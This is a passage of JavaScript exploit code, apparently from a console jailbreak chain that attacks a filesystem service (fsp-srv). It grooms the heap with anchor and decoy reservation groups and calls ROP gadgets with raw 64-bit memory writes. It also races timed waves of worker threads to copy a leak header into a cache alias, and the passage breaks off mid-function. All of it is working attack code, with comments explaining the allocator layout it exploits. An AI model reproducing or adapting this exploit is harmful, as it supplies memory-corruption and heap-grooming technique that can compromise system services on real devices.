import coreRuntime, {waitMs} from "../runtime.mjs";
import {log, verboseLog, isVerboseLogging} from "../logger.mjs";
import {formatCounterDeltaVector, formatCounterVector, formatOpenFootprint, formatStepState, formatWaveOutcome, formatWaveStateLine, heapCounterAt} from "../log-format.mjs";
import {isPathSafeHeader, stepCount} from "../helpers/alias-header.mjs";
import {openReservationGroupCycle, openReservationSessionCycle} from "../helpers/group-trace.mjs";
import {alignClassPageBursts, openClassPageBurst,
    releaseClassPageBurst, releaseClassPageBursts} from "../helpers/class-page.mjs";
import {runVmCopyWave, stopVmCopyWaveExecutor} from "../helpers/wave-vm.mjs";
import {PIN_W9_START_DELAY_NS, W9_START_DELAY_NS, setW9StartDelay} from "../helpers/wave.mjs";

const {
    GADGET_MEMSET,
    allocPage,
    call_rop,
    closeHandle,
    closeReservationGroup,
    executeWave,
    frameArgSlot,
    ipcStorageRead,
    openContentStorage,
    prepareReleaseRequest,
    readAllocationCounters,
    resetWaveState,
    roleSendCode,
    write32,
    write64,
    writeDirtyData
} = coreRuntime;

/**
 * Open the anchor reservation groups just before the candidate storage, so the class-13 slab
 * they carve sits below the class-51 array the candidate allocates. Closing them right after
 * the open returns a three-page block directly below the array: the free run the aim derives
 * from, manufactured instead of inherited.
 *
 * @returns {Promise<object>} Open groups and their allocation-counter footprint, or a failure.
 */
export async function openCandidateAnchor({pktBuf, rootSession}) {
    /*
     * The footprint bracket is a verbose trace only: the caller reads ok and groups, and no
     * decision reads the counters, so normal mode pays no extra cmd-1009 reads.
     */
    let before = null;
    let after = null;

    if (isVerboseLogging()) {
        before = readAllocationCounters(rootSession, pktBuf);
    }

    const group = openReservationGroupCycle({pktBuf, rootSession});

    if (group?.ok !== true) {
        return {ok: false, error: group?.error || "anchor reservation group failed"};
    }

    if (isVerboseLogging()) {
        after = readAllocationCounters(rootSession, pktBuf);

        await verboseLog("ANCHOR: 1 group(s) held before the candidate open" +
            formatOpenFootprint(before, after));
        await verboseLog("ANCHOR counters: before=" + formatCounterVector(before) +
            " · after=" + formatCounterVector(after) +
            " · delta=" + formatCounterDeltaVector(before, after));
    }

    return {ok: true, groups: [group], before, after};
}

/**
 * Release the anchor groups right after the candidate open. Their three-page blocks return to
 * bin 3 as the head, so the class-2 burst splits one from the bottom and leaves the run.
 *
 * Verbose only: the counters before and after the release, so a run whose anchor took a bin-3
 * block elsewhere can be compared slot by slot with one whose slab sat under the array.
 */
export async function closeCandidateAnchor(groups, pktBuf, rootSession = 0) {
    const closeCount = groups?.length || 0;
    const trace = isVerboseLogging() && closeCount > 0 && Boolean(rootSession);
    const before = trace ? readAllocationCounters(rootSession, pktBuf) : null;

    for (const group of groups || []) {
        closeReservationGroup(group, true, pktBuf);
    }

    if (isVerboseLogging() && closeCount > 0) {
        await verboseLog("ANCHOR: released " + closeCount + " group(s) after the candidate open");

        if (trace) {
            const after = readAllocationCounters(rootSession, pktBuf);

            await verboseLog("ANCHOR close counters: after=" + formatCounterVector(after) +
                " · delta=" + formatCounterDeltaVector(before, after));
        }
    }
}

/**
 * Open the decoy reservation group a stock rescue attempt holds below the anchor. It is the
 * same 59-object class-13 slab as the anchor. The class-55 slab carve that arrives at the sixth
 * content storage open takes this group's three-page block from bin 3 instead of the overflow
 * front, so the class-51 slab still carves directly above the anchor. Opening the decoy before
 * the anchor also absorbs a bin-3 block that would otherwise divert the anchor's own slab.
 *
 * @returns {Promise<object>} `{ok, group, before, after}` or a failure; nothing to close on failure.
 */
export async function openAnchorDecoy({pktBuf, rootSession}) {
    let before = null;
    let after = null;

    if (isVerboseLogging()) {
        before = readAllocationCounters(rootSession, pktBuf);
    }

    const group = openReservationGroupCycle({pktBuf, rootSession});

    if (group?.ok !== true) {
        return {ok: false, error: group?.error || "anchor decoy reservation group failed"};
    }

    if (isVerboseLogging()) {
        after = readAllocationCounters(rootSession, pktBuf);

        await verboseLog("ANCHOR DECOY: 1 group(s) held before the anchor" +
            formatOpenFootprint(before, after));
        await verboseLog("ANCHOR DECOY counters: before=" + formatCounterVector(before) +
            " · after=" + formatCounterVector(after) +
            " · delta=" + formatCounterDeltaVector(before, after));
    }

    return {ok: true, group, before, after};
}

/**
 * Release the decoy group right before the sixth content storage open. Its three-page block
 * becomes the bin-3 head the class-55 slab carve takes, so the class-51 slab still lands
 * directly above the anchor. The cleanup path uses `discardAnchorDecoy` instead, with no log.
 */
export async function closeAnchorDecoy(group, pktBuf, rootSession = 0) {
    if (!group) {
        return;
    }

    const trace = Boolean(rootSession);
    const before = trace && isVerboseLogging() ? readAllocationCounters(rootSession, pktBuf) : null;

    closeReservationGroup(group, true, pktBuf);

    await log("ANCHOR DECOY: released the group before the sixth content storage open; the class-55 slab carve takes its block, not the front.");

    if (isVerboseLogging() && trace) {
        const after = readAllocationCounters(rootSession, pktBuf);

        await verboseLog("ANCHOR DECOY close counters: after=" + formatCounterVector(after) +
            " · delta=" + formatCounterDeltaVector(before, after));
    }
}

/** Close a decoy group that never reached the sixth open; the anchor close follows in cleanup. */
export function discardAnchorDecoy(group, pktBuf) {
    if (!group) {
        return;
    }

    closeReservationGroup(group, true, pktBuf);
}

// ----- Candidate storage and cache alias (S13 and S14) -----

/**
 * S13: open the candidate storage and read the control bytes it has to match.
 * Nothing has been copied yet, so a failure here leaves no cache entry for
 * cleanup to retire. This runs after pin qualification and before the copy waves.
 */
export async function prepareCandidateStorage({
    config,
    helpers,
    candidateReady,
    pktBuf,
    rootSession,
    storageHandle,
    workerStateSafe
}) {
    let candidateHandle = 0;
    let primeHex = "";
    let failureReason = null;
    let controlHex = "";
    let aliasControlHex = "";
    let storagePrimeHex = null;
    let storagePrimeCounters = null;
    let allocationCost = null;
    let openCounters = null;
    let readbackBaselines = null;
    let baselinesCounters = null;

    if (candidateReady && workerStateSafe) {
        const controlBuf = allocPage(config.CONTROL_SIZE + 0x2000);
        call_rop(GADGET_MEMSET, controlBuf, 0xA5n, BigInt(config.CONTROL_SIZE));
        const controlRead = ipcStorageRead(storageHandle, 0, config.CONTROL_SIZE, controlBuf);

        if (controlRead.error === 0) {
            controlHex = helpers.readHexBytes(controlBuf, 16);
        }

        const aliasBuf = allocPage(0x1000);
        call_rop(GADGET_MEMSET, aliasBuf, 0xA5n, 16n);
        const aliasRead = ipcStorageRead(storageHandle, config.ALIAS_OFFSET, 16, aliasBuf);

        if (aliasRead.error === 0) {
            aliasControlHex = helpers.readHexBytes(aliasBuf, 16);
        }

        const offsetsDistinct = controlHex && aliasControlHex && controlHex !== aliasControlHex;

        if (!offsetsDistinct) {
            if (!controlHex || !aliasControlHex) {
                failureReason = "baseline-control-read-failed";
            } else {
                failureReason = "baseline-offsets-not-distinct";
            }

            candidateReady = false;
        } else {
            /*
             * The alias read left the storage's bucket-0 descriptor on the ALIAS_OFFSET block, so a
             * header landing in the storage array would still read back as unchanged. Read offset 0
             * once more to put the offset-0 block back in the descriptor: the storage becomes a
             * witness like the pin and the absorber. A failed or mismatched read only retires the
             * witness; the candidate path is untouched.
             */
            const tracePrime = isVerboseLogging();
            const primeBefore = tracePrime ? readAllocationCounters(rootSession, pktBuf) : null;
            const storagePrime = helpers.primeStorageOffsetZero({storageHandle});
            const primeAfter = tracePrime ? readAllocationCounters(rootSession, pktBuf) : null;

            if (storagePrime?.ok === true && storagePrime.hex === controlHex) {
                storagePrimeHex = storagePrime.hex;
            }

            if (primeBefore || primeAfter) {
                storagePrimeCounters = {before: primeBefore, after: primeAfter};
            }

            if (isVerboseLogging()) {
                await verboseLog("Storage prime: " +
                    (storagePrimeHex ? "bytes=" + storagePrimeHex :
                        "failed · detail=" + (storagePrime?.detail || "mismatch")) + ".");
            }
        }
    }

    if (candidateReady && workerStateSafe) {
        const countersBefore = readAllocationCounters(rootSession, pktBuf);
        let beforeHeap = null;

        if (countersBefore) {
            beforeHeap = countersBefore[5];
        }

        candidateHandle = openContentStorage(rootSession);

        if (!candidateHandle) {
            failureReason = "candidate-storage-open-failed";
        } else {
            const primeBuf = allocPage(0x1000);
            call_rop(GADGET_MEMSET, primeBuf, 0xA5n, 16n);
            const primeRead = ipcStorageRead(candidateHandle, 0, 16, primeBuf);

            if (primeRead.error === 0) {
                primeHex = helpers.readHexBytes(primeBuf, 16);
            }

            const primeMatchesControl = primeHex && primeHex === controlHex;

            if (!primeHex) {
                failureReason = "candidate-prime-read-failed";
            } else if (!primeMatchesControl) {
                failureReason = "candidate-prime-mismatch";
            }

            const countersAfter = readAllocationCounters(rootSession, pktBuf);
            let afterHeap = null;

            if (countersAfter) {
                afterHeap = countersAfter[5];
            }

            if (beforeHeap !== null && afterHeap !== null) {
                allocationCost = beforeHeap - afterHeap;
            }

            if (countersBefore || countersAfter) {
                openCounters = {before: countersBefore, after: countersAfter};
            }
        }

        /*
         * Prime the readback slots after the allocation counters, so allocation cost
         * measures only the open and the prime. Slots 1 to 9 get a real block each; slot 0
         * keeps the offset-0 block the alias turns into the prime. The nine block fills are
         * the largest counter-3 consumer between the candidate open and the alias entry,
         * so a verbose run brackets them with their own counters and logs them as an open.
         */
        if (candidateHandle && !failureReason) {
            const traceBaselines = isVerboseLogging();
            const baselinesBefore = traceBaselines ? readAllocationCounters(rootSession, pktBuf) : null;

            readbackBaselines = helpers.captureReadbackBaselines(candidateHandle,
                                                                 config, aliasControlHex);

            const baselinesAfter = traceBaselines ? readAllocationCounters(rootSession, pktBuf) : null;

            if (baselinesBefore || baselinesAfter) {
                baselinesCounters = {before: baselinesBefore, after: baselinesAfter};
            }
        }
    }

    if (!workerStateSafe) {
        failureReason = "worker-state-unsafe";
    } else if (!failureReason && !candidateReady) {
        failureReason = "candidate-not-ready";
    } else if (!failureReason && !candidateHandle) {
        failureReason = "candidate-storage-open-failed";
    } else if (!failureReason && !primeHex) {
        failureReason = "candidate-prime-read-failed";
    }

    return {ok: true, candidateReady, candidateHandle, primeHex,
        controlHex, storagePrimeHex, storagePrimeCounters,
        aliasControlHex, readbackBaselines, baselinesCounters, allocationCost, openCounters, failureReason};
}

/**
 * Open one content storage inside the anchor window and prime its offset-0 block.
 *
 * The open consumes a class-51 chunk while the anchor group holds its three-page block at the
 * free run's front, so it either takes the last stock chunk (the candidate then carves the
 * slab above the anchor) or carves that slab itself and owns chunk 0, the aim's landing spot.
 * It is the fifth open of the attempt: a fresh boot's class-55 stock holds exactly five chunks
 * and its small-class stocks keep five opens inside their chunks, so no side slab interleaves.
 *
 * Diagnostic and coverage: an open failure leaves the attempt on the historical path, and a
 * failed prime keeps the handle open (its class-51 chunk stays taken) but marks the prime
 * missing so no cross-read ever follows an entry with no block behind it. The counter bracket
 * always runs: `carved` says whether this open owns chunk 0 of the slab it carved (the aim's
 * landing spot) or took a stock chunk, and the caller releases a carved absorber before the
 * candidate open so the candidate takes chunk 0 back.
 *
 * @returns {Promise<object>} `{ok, handle, primeHex, carved, error}`; `handle` is open even on a
 *     failed prime and must be closed by the caller.
 */
export async function openAliasAbsorber({helpers, pktBuf, rootSession}) {
    const before = readAllocationCounters(rootSession, pktBuf);
    const handle = openContentStorage(rootSession);

    if (!handle) {
        return {ok: false, handle: 0, primeHex: null, carved: false, error: "absorber-open-failed"};
    }

    const prime = helpers.primeStorageOffsetZero({storageHandle: handle});
    const after = readAllocationCounters(rootSession, pktBuf);
    const carved = didAbsorberCarve(before, after);

    if (isVerboseLogging() && before && after) {
        await verboseLog("OPEN: label=absorber" + formatOpenFootprint(before, after));
    }

    if (prime?.ok === true) {
        if (isVerboseLogging()) {
            await verboseLog("Absorber storage prime: bytes=" + prime.hex + ".");
        }

        return {ok: true, handle, primeHex: prime.hex, carved, error: null};
    }

    return {ok: false, handle, primeHex: null, carved, error: prime?.detail || "absorber-prime-failed"};
}

/**
 * An open that carves the class-51 slab lowers the buffer-manager free state (c3) by the
 * slab's pages; an open served from a stock chunk leaves it flat, as the storage and
 * auxiliary opens do.
 */
function didAbsorberCarve(before, after) {
    const stateBefore = heapCounterAt(before, 3);
    const stateAfter = heapCounterAt(after, 3);

    return stateBefore !== null && stateAfter !== null && stateAfter < stateBefore;
}

/**
 * Allocate the buffers the direct path needs and initialize its pin state.
 */
export function prepareDirectAliasState(config) {
    const dirtyWriteBuf = allocPage(config.DIRTY_FILE_SIZE + 0x2000);
    call_rop(GADGET_MEMSET, dirtyWriteBuf, 0x66n, BigInt(config.DIRTY_FILE_SIZE));
    const dirtyWritePkt = allocPage(0x2000);

    return {
        dirtyWriteBuf,
        dirtyWritePkt,
        pinHandle: 0,
        pinFirstWaveQualified: false,
        wavesJoined: 0,
        wavesStarted: 0,
        workerStateSafe: true
    };
}

/**
 * Create and qualify the pin before the candidate storage exists. The candidate's cache entry
 * is allocated afterward, and every copy wave reuses this handle with `cmd 1009`.
 *
 * A pin wave is also a wave: the dirty write, reservation release and path copy churn the
 * allocator.
 *
 * Returns the waves it spent and whether the pin qualified; the caller decides what an
 * unqualified pin means for the rest of the attempt.
 */
export async function installDirectPin({
    config,
    helpers,
    copy,
    dirtyWriteBuf,
    dirtyWritePkt,
    shouldStop = null,
    onPinHandle = null
}) {
    const {
        REQ,
        analysis,
        dirtyFilePath,
        fragmentBufs,
        gates,
        pinPkt,
        pktBuf,
        rawScheduling,
        rootSession,
        savedHandle,
        sendIndices,
        triggerBuf,
        triggerHandle,
        waveData,
        waveExtra,
        workerResources
    } = copy;

    let pinHandle = 0;
    let pinFirstWaveQualified = false;
    let wavesJoined = 0;
    let wavesStarted = 0;
    let workerStateSafe = true;
    let pinWaves = 0;
    let failureReason = null;
    let diagnostics = null;
    let stateAfter = null;
    let groupTraceLogged = false;
    let previousPinStateKey = "";
    let frozenPinWaves = 0;

    while (!shouldStop?.() && !pinFirstWaveQualified &&
        pinWaves < config.MAX_PIN_WAVES) {
        pinWaves++;

        if (!writeDirtyData(savedHandle, dirtyFilePath, config.DIRTY_FILE_SIZE,
                            dirtyWriteBuf, dirtyWritePkt)) {
            failureReason = "dirty-write-failed";
            break;
        }

        resetWaveState(waveData.frames, waveData.backups, REQ,
                       waveData.pktBackups, gates, waveExtra);

        const payloadSetup = helpers.configurePayload([], {config, REQ, fragmentBufs, triggerBuf});

        if (!payloadSetup.configured) {
            failureReason = "payload-setup-failed";
            break;
        }

        const group = openReservationGroupCycle({config, label: "pin-group-cycle", pktBuf, rootSession});

        if (!group.ok) {
            failureReason = "reservation-failed";
            break;
        }

        /*
         * Once per attempt: the group is one 59-object carve, so a fresh slab here is the
         * first page-sized step of the copy phase and the number the drain analysis needs.
         */
        if (!groupTraceLogged) {
            groupTraceLogged = true;

            if (isVerboseLogging()) {
                await verboseLog("OPEN: label=pin-group" + formatOpenFootprint(group.before, group.held));
            }
        }

        prepareReleaseRequest(REQ[9], waveData.frames, sendIndices, group);
        write64(frameArgSlot(waveData.frames[12].frame,
                             waveData.frames[12].count, sendIndices[12], 0),
                BigInt(triggerHandle));
        write32(pinPkt + 0x18n, 200n);

        const pinRoles = config.PIN_WORKER_ROLES;
        setW9StartDelay(waveData, PIN_W9_START_DELAY_NS);

        let wave;
        try {
            wave = executeWave(waveData.frames, rawScheduling,
                               workerResources, gates, sendIndices,
                               pinRoles);
        } finally {
            setW9StartDelay(waveData, W9_START_DELAY_NS);
        }

        if (wave.started === pinRoles.length) {
            wavesStarted++;
        }

        if (wave.created < pinRoles.length ||
            wave.pinned < pinRoles.length ||
            wave.started < pinRoles.length) {

            const relCode = roleSendCode(waveData.frames, 9, sendIndices[9]);
            closeReservationGroup(group,
                                  wave.created < pinRoles.length ||
                relCode !== 0, pktBuf);
            workerStateSafe = wave.workerStateSafe === true;
            failureReason = "worker-start-failed";
            break;
        }

        if (wave.joined < pinRoles.length) {
            workerStateSafe = false;
            failureReason = "worker-join-failed";
            break;
        }

        wavesJoined++;

        const result = helpers.analyzeWave(wave, waveData, group, true,
                                           {...analysis, pinHandle, pinFirstWaveQualified});
        const previousPinHandle = pinHandle;
        pinHandle = result.pinHandle;

        if (onPinHandle && pinHandle !== previousPinHandle) {
            onPinHandle(pinHandle || 0);
        }

        pinFirstWaveQualified = result.pinFirstWaveQualified;

        if (result.pinDiagnostics?.created) {
            diagnostics = result.pinDiagnostics;
        }

        stateAfter = result.counterVector?.after || stateAfter;

        const releaseWasSent = roleSendCode(waveData.frames, 9, sendIndices[9]) === 0;
        closeReservationGroup(group, !releaseWasSent, pktBuf);

        /*
         * A pin wave always fails `pre-release`: the pin itself consumes 6960 of the 12272
         * bytes the group released, which is below the 9728 minimum by construction. Its
         * verdict is `pinFirstWaveQualified`, not the window.
         */
        const pinWaveAccepted = result.pinFirstWaveQualified === true;

        if (isVerboseLogging()) {
            await verboseLog(formatWaveStateLine("pin", pinWaves, pinWaveAccepted,
                                                 result.rejections, result.counterVector,
                                                 formatWaveOutcome(result)));
        }

        /* A pin that answered but missed its window cannot anchor the later copies. */
        if (!pinFirstWaveQualified && pinHandle) {
            closeHandle(pinHandle);
            pinHandle = 0;

            if (onPinHandle) {
                onPinHandle(0);
            }
        }

        if (result.commitResult !== 0) {
            failureReason = "commit-not-confirmed";
            break;
        }

        /*
         * A pin wave that leaves every counter exactly where the previous one found it will
         * repeat itself: same reservations, same pin open, same release. One repeat is allowed,
         * because a frozen vector does not prove the timing is frozen and the window is a timing
         * measurement the counters cannot see.
         */
        const pinState = pinStateKey(result.counterVector);

        if (pinFirstWaveQualified) {
            frozenPinWaves = 0;
        } else if (pinState === previousPinStateKey) {
            frozenPinWaves++;
        } else {
            frozenPinWaves = 0;
        }

        previousPinStateKey = pinState;

        if (frozenPinWaves >= config.PIN_FROZEN_WAVE_REPEATS) {
            failureReason = "pin-state-frozen";

            if (isVerboseLogging()) {
                await verboseLog("PIN: this wave left the heap counters of the previous one unchanged, " +
                    "so the next wave would repeat the same state; stopping the pin phase here.");
            }

            break;
        }

        await waitMs(0);
    }

    const pinReady = pinFirstWaveQualified && !failureReason;

    return {ok: pinReady, pinHandle, pinFirstWaveQualified,
        wavesJoined, wavesStarted, workerStateSafe, pinWaves,
        waves: pinWaves, diagnostics, stateAfter,
        failureReason: failureReason || (pinFirstWaveQualified ? null : "pin-not-qualified")};
}

/**
 * Identity of the heap state a wave saw, for the frozen-state check in `installDirectPin`: the
 * four snapshots the wave already reads, so the check costs no IPC. A warm-up wave reports no
 * vector, which is why the caller only compares the waves that create the pin.
 *
 * Exported so the rule can be tested without a console, the way `learnPinCost` is.
 */
export function pinStateKey(counterVector) {
    if (!counterVector) {
        return "";
    }

    const snapshots = [counterVector.before, counterVector.held, counterVector.pre, counterVector.after];
    const parts = snapshots.map(snapshot => {
        if (!Array.isArray(snapshot)) {
            return "-";
        }

        return snapshot.join(",");
    });

    return parts.join("|");
}

/**
 * S14: copy the candidate into the cache alias, one nul-write step at a time. A step is accepted
 * when a single wave stays inside its window, holds enough of the field in cache, and changes no
 * path it should not.
 *
 * `copy` is the address bag the caller already built, carrying the packets, the wave layout and
 * the analysis subset. `waveState` carries the counters and worker verdict from the pin and
 * warm-up waves.
 */
export async function installCacheAlias({
    config,
    helpers,
    copy,
    waveState,
    candidateHandle,
    primeHex,
    renamePathBuffers = null,
    shouldStop = null
}) {
    const {
        REQ,
        analysis,
        pinPkt,
        pktBuf,
        rootSession,
        savedHandle,
        sendIndices,
        triggerHandle,
        vmWave,
        vmSeries,
        waveData
    } = copy;

    let workerStateSafe = waveState.workerStateSafe;
    let wavesJoined = waveState.wavesJoined;
    let wavesStarted = waveState.wavesStarted;
    let groupTraceLogged = false;
    let copyGroupDelta = null;
    let seriesFactory = null;
    let seriesMember = null;
    let seriesOuterOpen = false;
    let pinHandle = analysis.pinHandle || 0;
    let pinFirstWaveQualified = analysis.pinFirstWaveQualified === true;
    let candidateCacheNeedsRetirement = false;
    let stoppedByUser = Boolean(shouldStop?.());

    let aliasInstalled = false;
    let copyWavesTotal = 0;
    let canaryFlipWaves = 0;
    let canaryTypeFlipWaves = 0;
    let canaryReadFailWaves = 0;
    let copyStepsCompleted = 0;
    let copyStepsExpected = 0;
    let copyEndState = null;
    let copyFailureReason = null;
    /*
     * Class-2 pages charged for this attempt's burst. Held for the whole copy phase and
     * released before this function returns, so attempt N+1 sees the heap it was calibrated on.
     */
    let classPageBursts = [];
    let classPageReady = true;
    const copyStepFailures = [];
    const copyFailureCounts = Object.create(null);

    const noteCopyFailure = reason => {
        copyFailureCounts[reason] = (copyFailureCounts[reason] || 0) + 1;
    };

    const closeSeriesGroup = () => {
        if (!seriesMember) {
            return;
        }

        closeReservationGroup(seriesMember, seriesOuterOpen, pktBuf);
        seriesMember = null;
        seriesOuterOpen = false;
    };

    const closeSeriesFactory = () => {
        closeSeriesGroup();

        if (!seriesFactory) {
            return;
        }

        closeReservationGroup(seriesFactory, false, pktBuf);
        seriesFactory = null;
    };

    if (stoppedByUser) {
        copyFailureReason = "stopped-by-user";
    } else if (!workerStateSafe) {
        copyFailureReason = "worker-state-unsafe";
    } else if (!candidateHandle) {
        copyFailureReason = "candidate-storage-unavailable";
    } else if (!primeHex) {
        copyFailureReason = "candidate-prime-read-unavailable";
    } else if (!vmWave?.pool?.launched) {
        copyFailureReason = "vm-copy-wave-unavailable";
    } else if (!vmSeries) {
        copyFailureReason = "vm-copy-series-unavailable";
    }

    /*
     * Charge the class-2 pages the arm asks for before the first reservation group opens.
     *
     * The group's class-13 slab is three pages, the same shape as the free run under the array,
     * so a group opened while that run is whole can carve it and give it back on release, which
     * is the three-page run the calibrated aim assumes. One page held first makes the run two
     * pages, and a three-page slab no longer fits in it. Holding from before the first group
     * also covers the case where the release never returns pages at all (ALLOC-09): the page is
     * off the heap either way.
     *
     * Placed after the candidate is open on purpose: a page charged before it would move the
     * descriptor array itself, while here the run below it shrinks.
     */
    const burstTarget = Number(config.CLASS_PAGE_BURST_PAGES) || 0;

    if (burstTarget > 0 || classPageBursts.length > 0) {
        const burstOpen = index => openClassPageBurst({rootSession, pktBuf,
            label: "copy-class-page-" + String(index + 1)});
        const aligned = alignClassPageBursts({held: classPageBursts, target: burstTarget,
            open: burstOpen, release: burst => releaseClassPageBurst(burst, pktBuf)});

        classPageBursts = aligned.held;

        if (aligned.ok !== true) {
            classPageReady = false;
            copyFailureReason = "class-page-" + String(aligned.error);
            noteCopyFailure(copyFailureReason);
            await log("CLASS PAGE: refusing the copy phase, " + String(aligned.error) +
                " · held=" + classPageBursts.length);
        } else {
            const charges = classPageBursts.map(burst => "0x" +
                (Number.isSafeInteger(burst.charged) ? Number(burst.charged).toString(16) : "?"));

            if (isVerboseLogging()) {
                const deltas = classPageBursts
                    .filter(burst => Array.isArray(burst.before) && Array.isArray(burst.after))
                    .map(burst => formatCounterDeltaVector(burst.before, burst.after));

                await verboseLog("CLASS PAGE: target=" + burstTarget + " held=" +
                    classPageBursts.length + " opened=" + aligned.opened +
                    " released=" + aligned.released + " charged=[" + charges.join(",") + "]" +
                    (deltas.length ? " · delta=[" + deltas.join(" | ") + "]" : ""));
            }
        }
    }

    if (hasCacheAliasPrerequisites(workerStateSafe, candidateHandle,
                                   primeHex, stoppedByUser) &&
        classPageReady && vmWave?.pool?.launched && vmSeries) {

        /*
         * The 18-byte leak prefix is the alias offset as 8 bytes little-endian, the
         * eight-byte range, the data flag, and the NUL that leaves the entry clean. A
         * step writes up to one zero byte, so the plan length is the header's zero
         * count, not a fixed seven.
         */
        const leakPrefix = config.CACHE_ALIAS_PREFIX.slice();
        const steps = helpers.nulWrites(leakPrefix);
        copyStepsExpected = steps.length;

        /*
         * The header travels as a path, so a byte the normalizer cannot read makes every
         * step copy nothing while the wave gates still pass. Reject the plan here, before
         * the copy spends a wave, and name the reason.
         */
        if (!isPathSafeHeader(leakPrefix)) {
            copyFailureReason = "header-not-path-safe";
            noteCopyFailure(copyFailureReason);
        } else if (steps.length !== stepCount(leakPrefix)) {
            copyFailureReason = "invalid-copy-plan";
            noteCopyFailure("invalid-copy-plan");
        } else {
            /*
             * The first field copy can dirty the cache entry even when a later
             * timing gate rejects that wave, so cleanup has to retire it.
             */
            candidateCacheNeedsRetirement = true;

            const staged = vmSeries.prepareSteps(steps);
            let allStepsOk = true;

            if (staged?.ok !== true) {
                allStepsOk = false;
                copyFailureReason = "copy-series-staging-failed";
                noteCopyFailure(copyFailureReason);

                if (isVerboseLogging()) {
                    await verboseLog("VM copy series staging failed: " +
                        String(staged?.error || "unknown"));
                }
            } else if (isVerboseLogging()) {
                await verboseLog("VM copy series: staged " + steps.length +
                    " payload steps for native preparation");
            }

            for (let stepIdx = 0; stepIdx < steps.length && allStepsOk &&
                !stoppedByUser && !shouldStop?.(); stepIdx++) {
                let stepConfirmed = false;
                let stepAttempts = 0;
                let stepWaves = 0;
                let stepGroupAttempts = 0;
                let stepWindowFail = 0;
                let stepPreLow = 0;
                let stepPathMiss = 0;
                const stepGateFailures = Object.create(null);
                const stepShapeMissing = Object.create(null);
                const stepPathReplyFailures = Object.create(null);
                const stepSendFailures = Object.create(null);
                const stepMarginRange = {min: null, max: null};
                const stepCacheRange = {min: null, max: null};
                let stepHardFailure = null;
                let stepLastState = null;
                let acceptedResult = null;
                let stepProgressReported = false;
                const stepProgressThreshold = Math.ceil(config.MAX_COPY_WAVES_PER_STEP / 2);

                for (let waveAttempt = 0;
                    waveAttempt < config.MAX_COPY_WAVES_PER_STEP &&
                    !stoppedByUser && !shouldStop?.(); waveAttempt++) {
                    stepAttempts++;

                    let renameInputBefore = null;
                    const scratch = vmSeries.prepareScratch({
                        stepIndex: stepIdx,
                        savedHandle
                    });

                    if (scratch?.ok !== true) {
                        if (isVerboseLogging()) {
                            await verboseLog("VM copy series scratch failed: " +
                                String(scratch?.error || "unknown"));
                        }

                        if (scratch?.failure === "vm-copy-series-failed") {
                            workerStateSafe = false;
                            stepHardFailure = "vm-copy-wave-timeout";
                        } else {
                            stepHardFailure = scratch?.failure || "reservation-failed";
                        }

                        noteCopyFailure(stepHardFailure);
                        allStepsOk = false; break;
                    }

                    if (!seriesFactory) {
                        const opened = openReservationSessionCycle({pktBuf, rootSession});

                        if (opened?.ok !== true) {
                            if (isVerboseLogging()) {
                                await verboseLog("VM copy series factory failed: " +
                                    String(opened?.error || "unknown"));
                            }

                            stepHardFailure = "reservation-failed";
                            noteCopyFailure(stepHardFailure);
                            allStepsOk = false; break;
                        }

                        seriesFactory = opened;
                    }

                    const groupAttemptLimit = Math.max(1,
                                                       Number(config.MAX_COPY_GROUP_ATTEMPTS) || 1);
                    const groupRetryPauseMs = Number(config.GROUP_RETRY_PAUSE_MS) > 0
                        ? Number(config.GROUP_RETRY_PAUSE_MS) : 0;
                    let group = null;

                    /*
                     * Retry only the group build, never the scratch phase above it: the dirty
                     * write stays outstanding until the next wave's Commit, so rewriting it
                     * before a wave runs would push the save over its dirty cap. A failed
                     * native run also closes its cloned member handle before returning.
                     *
                     * The strict allocation delta reads a global counter across the 59 creates,
                     * so a foreign allocation or free in that window fails it; a short pause
                     * between attempts lets a transient burst of traffic pass.
                     */
                    for (let groupAttempt = 1; groupAttempt <= groupAttemptLimit; groupAttempt++) {
                        stepGroupAttempts++;
                        group = vmSeries.prepareGroup({factory: seriesFactory, rootSession});

                        if (group?.ok === true) {
                            break;
                        }

                        if (isVerboseLogging()) {
                            verboseLog("VM copy series group failed (attempt " + groupAttempt +
                                "/" + groupAttemptLimit + "): " +
                                String(group?.error || "unknown")).catch(() => {});
                        }

                        /*
                         * A resident VM run that timed out may still have its worker alive;
                         * retrying it would race that worker on the same VM instance.
                         */
                        if (group?.failure === "vm-copy-series-failed") {
                            break;
                        }

                        if (groupAttempt < groupAttemptLimit && groupRetryPauseMs > 0) {
                            await waitMs(groupRetryPauseMs);
                        }
                    }

                    if (group?.ok !== true) {
                        if (group?.failure === "vm-copy-series-failed") {
                            workerStateSafe = false;
                            stepHardFailure = "vm-copy-wave-timeout";
                        } else {
                            stepHardFailure = group?.failure || "reservation-failed";
                        }

                        noteCopyFailure(stepHardFailure);
                        allStepsOk = false; break;
                    }

                    if (renamePathBuffers && isVerboseLogging()) {
                        renameInputBefore = helpers.captureRenameInputState(REQ, renamePathBuffers);
                    }

                    seriesMember = group;
                    seriesOuterOpen = true;

                    /* One line per attempt: whether the group carved a fresh slab here too. */
                    if (!groupTraceLogged) {
                        groupTraceLogged = true;
                        copyGroupDelta = group.before && group.held
                            ? Number(group.before[5]) - Number(group.held[5]) : null;

                        if (isVerboseLogging()) {
                            await verboseLog("OPEN: label=copy-group" + formatOpenFootprint(group.before, group.held));
                        }
                    }

                    /*
                     * One line per step says which shape ran. Queued without an await, because a
                     * microtask between the group and the wave is what the group trace refuses to pay.
                     */
                    if (isVerboseLogging()) {
                        verboseLog("Copy group: step " + (stepIdx + 1) + "/" + steps.length +
                            (stepAttempts > 1 ? " retries on" : " opens") +
                            " its own group and releases it.").catch(() => {});
                    }

                    const createPinThisWave = pinHandle === 0;
                    write32(pinPkt + 0x18n, BigInt(createPinThisWave ? 200 : 1009));

                    const expectedWorkers = config.WORKER_COUNT;
                    const vmRun = runVmCopyWave(vmWave, {
                        group,
                        triggerHandle,
                        expectedWorkers
                    });

                    if (!vmRun.ok) {
                        workerStateSafe = false;

                        /*
                         * A timed-out wave can still have workers inside their plan. Stop and
                         * join them before closing the group: an unanswered worker may still
                         * send on that session, and a close request racing it can wedge
                         * fsp-srv. When the join fails the group stays untouched for the
                         * reboot, and the unsafe state skips the rest of the cleanup IPC.
                         */
                        const waveStopped = stopVmCopyWaveExecutor(vmWave);

                        if (waveStopped.ok === true) {
                            closeReservationGroup(group, true, pktBuf);
                        }

                        seriesMember = null;
                        seriesOuterOpen = false;
                        stepHardFailure = "vm-copy-wave-timeout";
                        noteCopyFailure(stepHardFailure);
                        allStepsOk = false;

                        if (isVerboseLogging()) {
                            await verboseLog("VM copy wave failed: " +
